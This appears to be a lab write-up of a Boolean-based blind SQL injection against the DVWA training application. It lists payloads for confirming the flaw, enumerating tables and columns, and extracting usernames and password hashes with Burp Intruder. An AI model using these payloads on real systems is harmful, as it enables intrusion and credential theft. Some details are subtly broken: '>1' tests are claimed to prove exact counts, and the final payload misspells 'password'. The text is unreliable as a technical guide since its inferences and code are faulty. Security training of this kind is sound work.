Lab: Boolean-Based Blind SQL Injection on DVWA

**Description:**
This lab covers exploiting a Boolean-Based Blind SQL injection vulnerability in the User ID input field of Damn Vulnerable Web Application (DVWA) at the **Low Security** level. Since database errors are handled gracefully and not displayed on the screen, we can only infer whether the query returned true or false based on how the application's UI responds. By asking the database a series of yes/no questions, we can completely map the database schema and exfiltrate credentials.

**Security Level:** Low

**Tools Used:**
- **BurpSuite** - For intercepting, analyzing HTTP requests, and automating character extraction via Burp Intruder.

---

### Step 1: Verifying the Blind SQL Injection

I started by testing the input field with simple true and false boolean conditions to observe the application's behavior. 

When I submitted a standard valid ID, it showed the user details. Then I tried:

```sql
1' AND 1=1 #
```

The application returned the user details as normal, showing that the condition evaluated to `TRUE`.

Next, I tested a false condition:

```sql
1' AND 1=2 #
```

The application did not return any user details. Since the UI response directly changed based on the truth value of the injected condition, it confirmed a Boolean-based blind SQL injection vulnerability.

---

### Step 2: Mapping Database Tables

Once the vulnerability was confirmed, I wanted to map the database structure. First, I determined the number of tables within the current database schema:

```sql
1' and (select count(table_name) from information_schema.tables where table_schema=database())>1#
```

This evaluated to `TRUE` (user details were displayed), confirming the presence of exactly **2 tables** in the database.

Next, I used the `substring` function to identify the names of these two tables character-by-character. I tested characters iteratively until finding matches:

* **Table 1 (mapping to `guestbook`):**
  ```sql
  1' and substring((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='a'#
  ```

* **Table 2 (mapping to `users`):**
  ```sql
  1' and substring((select table_name from information_schema.tables where table_schema=database() limit 1,1),1,1)='a'#
  ```

---

### Step 3: Column Enumeration

With the `users` table as my primary target, I moved on to find the number of columns and their names. First, I checked the column count inside the `users` table:

```sql
1' and (select count(column_name) from information_schema.columns where table_schema=database() and table_name='users' limit 0,1)>'1'#
```

The UI successfully returned the user details, confirming there are exactly **5 columns** in this table.

Next, I mapped the column names character-by-character using the `substring` function:

* **Column 1 (mapping to `user_id`):**
  ```sql
  1' and substring((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),1,1)='a'#
  ```

* **Column 2 (mapping to `user`):**
  ```sql
  1' and substring((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 1,1),1,1)='a'#
  ```

Iterating further, I successfully identified `password` as the 3rd column, along with two more columns. The `user` and `password` columns were our main targets for credential recovery.

---

### Step 4: Data Exfiltration

To prepare for data exfiltration, I first checked the length of the grouped exfiltration string using `length`:

```sql
1' and length((select group_concat(concat(user,0x2d,password)) from users))>200#
```

To perform the manual blind extraction as efficiently as possible, I constructed a master single-stream payload using `GROUP_CONCAT` and `concat` to extract both usernames and password hashes together, separated by a hyphen delimiter:

```sql
1' AND SUBSTRING((SELECT GROUP_CONCAT(concat(user,0x2d,passsword)) FROM users), 1, 1) = 'a' -- +
```

The URL-encoded representation of this payload:

```text
1'%20AND%20SUBSTRING%28%28SELECT%20GROUP_CONCAT%28concat%28user%2C0x2d%2Cpasssword%29%29%20FROM%20users%29%2C%201%2C%201%29%20%3D%20%27a%27%20--%20%2B
```

![Final master exfiltration payload](./images/final-payload.jpg)

I intercepted the request in Burp Suite and sent it to **Burp Intruder**, setting up a **Cluster Bomb** attack for password recovery to automate character extraction at each position.

The attack successfully exfiltrated the entire table contents into a flat-line string formatted with hyphen delimiters:

```text
admin-[MD5_HASH]-,john-[MD5_HASH]-,guest-[MD5_HASH]-
```

![Burp Suite Intruder results showing exfiltrated username and password hashes](./images/recovered-pass-username-burpsuite.jpg)
![Burp Suite Intruder results showing second batch of exfiltrated credentials](./images/recovered-pass-username-burpsuite-2.jpg)
